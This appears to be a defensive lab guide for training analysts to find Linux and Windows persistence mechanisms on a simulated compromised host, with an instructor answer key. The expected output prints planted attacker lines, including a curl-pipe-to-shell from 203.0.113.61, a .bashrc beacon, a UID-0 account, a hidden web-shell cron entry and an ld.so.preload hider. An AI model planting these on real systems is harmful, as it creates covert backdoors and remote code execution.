# Lab 03-07 — Endpoint Persistence Investigation (Linux and Windows)

| Item | Value |
|---|---|
| Lab ID | `ccnacbr-lab-03-07-endpoint-persistence-investigation` |
| Track / Module | Security — CCNA Cybersecurity — [03 Host-Based Analysis](../../README.md) |
| Level | 2 Intermediate |
| Difficulty | Advanced |
| Estimated time | 210 minutes |
| Platforms | VirtualBox, VMware Workstation, Hyper-V |
| Requirements | Ubuntu 24.04 with Python 3 (free); optional Windows 11 evaluation with Sysmon and Autoruns |
| Exam mapping | CCNA Cybersecurity 200-201 v1.2 — 3.2, 3.3.c, 3.3.d, 3.4.a–c, 3.5 |
| Validation status | Static review — `build_host.py` and `persist_hunt.py` (both configurations) were run here; section 10 is real output. The Windows events are a synthetic export |

## 1. Objective

- Know where Linux and Windows keep persistence: systemd (system and user), cron (system, cron.d, user spools), shell profiles,
  `authorized_keys`, `ld.so.preload`, `rc.local`, accounts, SUID; Run keys, scheduled tasks, Startup folder, services, WMI subscriptions.
- Read the OS evidence for each (files, `systemctl`, `crontab`, Sysmon 1/11/13/19/20/21, Security 4698, System 7045).
- Find why a hunt missed most of them (scope faults) and fix it.
- Build a timeline, separate IOCs from IOAs and label the evidence types.

**Success criteria (measurable):** initial configuration reproduces 5 findings; your corrected configuration reproduces all 18; each
finding labelled with OS component and ATT&CK technique; F1–F5 (answer key) documented; IOC/IOA table and timeline produced.

## 2. Scenario

An intruder had a night on two hosts: Linux application server APP03 and Windows workstation WS12. The previous analyst ran the
team's old hunt checklist and reported "three Linux items, two Windows items — cleaned". The machines were re-infected within an hour.
You have APP03's file tree (rebuilt by a script) and WS12's event export.

## 3. Required Devices

| Device | Role | Suggested image | Free option | Qty |
|---|---|---|---|---|
| ANALYST | Builds the tree, runs the hunt | Ubuntu 24.04 | Yes | 1 |
| CL1 (optional) | Compare with a live Windows host using Autoruns | Windows 11 Enterprise evaluation + Sysmon | Yes (90 days) | 1 |

## 4. Topology

```mermaid
flowchart LR
    APP03["APP03 file tree<br/>(build_host.py)"] --> HUNT["persist_hunt.py<br/>+ hunt-config.json"]
    WS12["WS12 events<br/>Sysmon / Security / System"] --> HUNT
    HUNT --> OUT["findings, timeline,<br/>IOC / IOA"]
```

## 5. IP Addressing Table

| Item | Value |
|---|---|
| Download / beacon host in the planted files | 203.0.113.61 |
| ANALYST | 10.20.99.15 |

## 6. VLAN Table

Not applicable.

## 7. Configuration Files

| File | Purpose |
|---|---|
| [scripts/build_host.py](scripts/build_host.py) | Builds APP03's tree with benign and planted files and attacker mtimes |
| [scripts/persist_hunt.py](scripts/persist_hunt.py) | Hunt engine (11 Linux checks, Windows event reader) |
| [configs/initial/hunt-config.json](configs/initial/hunt-config.json) | Checklist as handed over (faulty scope) |
| [configs/final/hunt-config.json](configs/final/hunt-config.json) | Corrected scope |
| [data/ws12-events.jsonl](data/ws12-events.jsonl) | WS12 event export |
| [answer-key/ANSWER-KEY.md](answer-key/ANSWER-KEY.md) | Instructor answer key |

## 8. Implementation Steps

**Task 1 — Reproduce the miss.** `python3 scripts/build_host.py app03` then
`python3 scripts/persist_hunt.py configs/initial/hunt-config.json app03 data/ws12-events.jsonl`. Five findings. Note them.

**Task 2 — Linux by hand (3.2, 3.5).** Walk the tree as you would on the live host:

```bash
ls -la --time-style=+%F_%R app03/etc/systemd/system app03/etc/cron.d app03/var/spool/cron/crontabs
find app03/home -path '*/.config/systemd/user/*' -o -name authorized_keys -o -name .bashrc | xargs ls -l --time-style=+%F_%R
cat app03/etc/ld.so.preload app03/etc/rc.local; awk -F: '$3==0' app03/etc/passwd
find app03 -perm -4000 -type f
```

On a live host you would add `systemctl list-unit-files --state=enabled`, `systemctl --user -M ops@ list-unit-files`, `crontab -l -u www-data`,
`ldd /bin/ls` (shows a preloaded library) and `journalctl -u dbus-broker-helper`. What does each planted item do, and which OS component runs it?

**Task 3 — Windows events (3.2, 3.5).** `jq -r '[.UtcTime,.Channel,.EventID] | @tsv' data/ws12-events.jsonl`. Explain each event ID. Why is a task
named `\Microsoft\Windows\UpdateOrchestrator\Refresh` suspicious when it runs `C:\ProgramData\Intel\igfxupd.exe`? Why do WMI subscriptions need
three events (filter, consumer, binding)?

**Task 4 — Fix the hunt.** Copy `configs/initial/hunt-config.json` to `configs/work.json`, add checks and event IDs until the hunt reports
everything you found by hand. Which faults (answer key F1–F5) did you hit?

**Task 5 — Timeline.** Sort the Linux findings by mtime and the Windows ones by `UtcTime`. What does ten mechanisms in ten minutes suggest?
Why are mtimes only indirect evidence, and what corroborates them on a real host?

**Task 6 — IOC vs IOA and evidence (3.3.c, 3.3.d, 3.4).** Table: indicator, IOC or IOA, best/corroborative/indirect, how you would hunt
for it on other hosts.

**Task 7 — Optional live comparison.** On a clean Windows VM run Autoruns (hide Microsoft entries) and `Get-CimInstance -Namespace root\subscription -ClassName __EventFilter`.
Record the baseline; it is what "normal" looks like.

## 9. Verification

| Check | Pass condition |
|---|---|
| Initial | 5 findings (3 Linux, 2 Windows) |
| Corrected | 18 findings (10 Linux, 8 Windows); `SecurityHealth` still ignored |
| Explanations | Every finding mapped to an OS component and technique |
| Timeline | Linux 03:10–03:19, Windows 03:41–03:44 UTC |
| IOC/IOA | ≥ 6 IOCs and ≥ 4 IOAs with evidence type |

## 10. Expected Output

As run here (initial, then corrected; long lines shortened):

```text
$ python3 scripts/persist_hunt.py configs/initial/hunt-config.json app03 data/ws12-events.jsonl
== Linux APP03 (4 of 11 checks enabled)
L T1543.002 systemd service              etc/systemd/system/dbus-broker-helper.service: ExecStart=/var/lib/.cache/dbh  mtime=2026-12-02 03:10
L T1136.001 local account (UID 0)        etc/passwd: systemd-coredump2:x:0:0::/root:/bin/bash  mtime=2026-12-02 03:17
L T1098.004 SSH authorized keys          home/ops/.ssh/authorized_keys: ssh-ed25519 AAAAC3...AttackerKey... root@kali  mtime=2026-12-02 03:15
== Windows WS12 (event ids [1, 13])
W 2026-12-02T03:41:10Z Sysmon/1     process created          schtasks /create /tn "\Microsoft\Windows\UpdateOrchestrator\Refresh" /tr ...
W 2026-12-02T03:41:55Z Sysmon/13    registry value set       HKU\S-1-5-21-1111-2222-3333-1104\Software\Microsoft\Windows\CurrentVersion\Run\IntelGfx = ...

$ python3 scripts/persist_hunt.py configs/final/hunt-config.json app03 data/ws12-events.jsonl
== Linux APP03 (11 of 11 checks enabled)
L T1543.002 systemd service              etc/systemd/system/dbus-broker-helper.service: ExecStart=/var/lib/.cache/dbh  mtime=2026-12-02 03:10
L T1543.002 systemd user service         home/ops/.config/systemd/user/tracker-sync.service: ExecStart=/bin/sh -c 'curl -s http://203.0.113.61/t | sh'  ...
L T1053.003 cron                         etc/cron.d/apt-compat-check: */7 * * * * root /var/lib/.cache/dbh --ping  mtime=2026-12-02 03:12
L T1053.003 cron (user)                  var/spool/cron/crontabs/www-data: @reboot /bin/sh -c 'nohup python3 /var/www/html/.well-known/s.py &'  ...
L T1546.004 shell configuration          home/ops/.bashrc: export PROMPT_COMMAND='history -a; /usr/bin/curl -s -m1 http://203.0.113.61/p?u=$USER >/de  ...
L T1098.004 SSH authorized keys          home/ops/.ssh/authorized_keys: ssh-ed25519 AAAAC3...AttackerKey... root@kali  mtime=2026-12-02 03:15
L T1574.006 dynamic linker hijacking     etc/ld.so.preload: /usr/lib/x86_64-linux-gnu/libprocesshider.so  mtime=2026-12-02 03:16
L T1037.004 RC scripts                   etc/rc.local: /var/lib/.cache/dbh &  mtime=2026-12-02 03:18
L T1136.001 local account (UID 0)        etc/passwd: systemd-coredump2:x:0:0::/root:/bin/bash  mtime=2026-12-02 03:17
L T1548.001 setuid                       usr/local/sbin/ntpdate-helper  mode=0o4755  mtime=2026-12-02 03:19
== Windows WS12 (event ids [1, 11, 13, 19, 20, 21, 4698, 7045])
W 2026-12-02T03:41:10Z Sysmon/1     process created          schtasks /create /tn "\Microsoft\Windows\UpdateOrchestrator\Refresh" ...
W 2026-12-02T03:41:10Z Security/4698  scheduled task created   \Microsoft\Windows\UpdateOrchestrator\Refresh
W 2026-12-02T03:41:55Z Sysmon/13    registry value set       HKU\...\CurrentVersion\Run\IntelGfx = C:\ProgramData\Intel...
W 2026-12-02T03:42:30Z Sysmon/11    file created             C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\OneDriveHelper.lnk
W 2026-12-02T03:43:05Z System/7045  service installed        C:\ProgramData\Intel\igfxupd.exe -svc
W 2026-12-02T03:44:20Z Sysmon/19    WMI filter               SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA ...
W 2026-12-02T03:44:20Z Sysmon/20    WMI consumer             C:\ProgramData\Intel\igfxupd.exe -wmi
W 2026-12-02T03:44:21Z Sysmon/21    WMI binding              CommandLineEventConsumer.Name="GfxConsumer"
```

## 11. Troubleshooting Scenarios

The planted faults are hunt-scope faults F1–F5 in the [answer key](answer-key/ANSWER-KEY.md). Environment issues:

| Symptom | Cause | Fix |
|---|---|---|
| `KeyError` for a check name | Typo in `linux_checks` | Use the names in `persist_hunt.py` `LINUX` |
| All mtimes show today | Tree copied without preserving times (`cp` without `-p`) | Rebuild with `build_host.py` |
| SUID check finds nothing | Filesystem mounted `nosuid` or file copied without mode | Rebuild in a normal directory |

## 12. Final Solution

Use `configs/final/hunt-config.json`. APP03 has ten persistence mechanisms, all pointing to `/var/lib/.cache/dbh`, 203.0.113.61 or a web shell
under `.well-known`; WS12 has five mechanisms for `C:\ProgramData\Intel\igfxupd.exe`. Removing only the five originally reported items left
thirteen others — the reason for the re-infection.

## 13. Lessons Learned

- Persistence hides in many small OS components; a hunt is only as good as its scope.
- Attackers stack mechanisms — if you find one, assume more.
- Event IDs 4698, 7045 and Sysmon 19–21 are as important as process creation for persistence.
- Timestamps help build a story but are easy to forge; corroborate them.

## 14. Cleanup and Reset

`rm -rf app03 configs/work.json`. Nothing is installed or executed from the planted files.
